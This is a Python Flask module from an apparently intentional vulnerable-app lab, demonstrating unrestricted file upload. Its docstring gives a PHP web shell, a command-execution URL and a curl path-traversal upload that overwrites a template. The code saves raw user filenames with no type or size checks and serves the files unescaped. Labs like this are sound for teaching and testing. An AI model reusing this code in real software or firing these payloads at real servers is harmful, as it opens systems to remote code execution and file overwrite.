"""
modules/vulnerable_app_modules/file_upload.py
VULNERABILITY: Unrestricted File Upload — A04:2021
  - No file extension or MIME type validation
  - Uses raw user-supplied filename (path traversal possible)
  - Uploaded files served directly from web-accessible directory
EXPLOIT:
  1. Upload shell.php containing: <?php system($_GET['cmd']); ?>
     Then: GET /uploads/shell.php?cmd=whoami
  2. Path traversal filename: ../templates/pwned.html
     curl -F "file=@evil.html;filename=../templates/index.html" http://localhost:5000/upload
"""
import os
from flask import Blueprint, request, render_template, current_app

upload_bp = Blueprint('file_upload', __name__)

UPLOAD_FOLDER = 'uploads'
os.makedirs(UPLOAD_FOLDER, exist_ok=True)


@upload_bp.route('/upload', methods=['GET', 'POST'])
def file_upload():
    uploaded = None; error = None
    if request.method == 'POST':
        f = request.files.get('file')
        if f and f.filename:
            # !! VULNERABLE !! — raw filename from user (path traversal!)
            # !! VULNERABLE !! — no extension check, no MIME validation
            # !! VULNERABLE !! — no file size limit
            filename = f.filename
            filepath = os.path.join(UPLOAD_FOLDER, filename)
            f.save(filepath)
            uploaded = filename
    files = []
    try: files = os.listdir(UPLOAD_FOLDER)
    except: pass
    return render_template('vulnerable/file_upload.html', uploaded=uploaded,
                           files=files, error=error)


@upload_bp.route('/uploads/<path:filename>')
def serve_upload(filename):
    """
    VULNERABILITY: Serves any uploaded file including webshells.
    A real server would execute .php / .py files.
    """
    filepath = os.path.join(UPLOAD_FOLDER, filename)
    if os.path.exists(filepath):
        with open(filepath, 'r', errors='replace') as f:
            content = f.read()
        return f"<pre style='background:#000;color:#0f0;padding:1rem'>{content}</pre>"
    return "File not found", 404
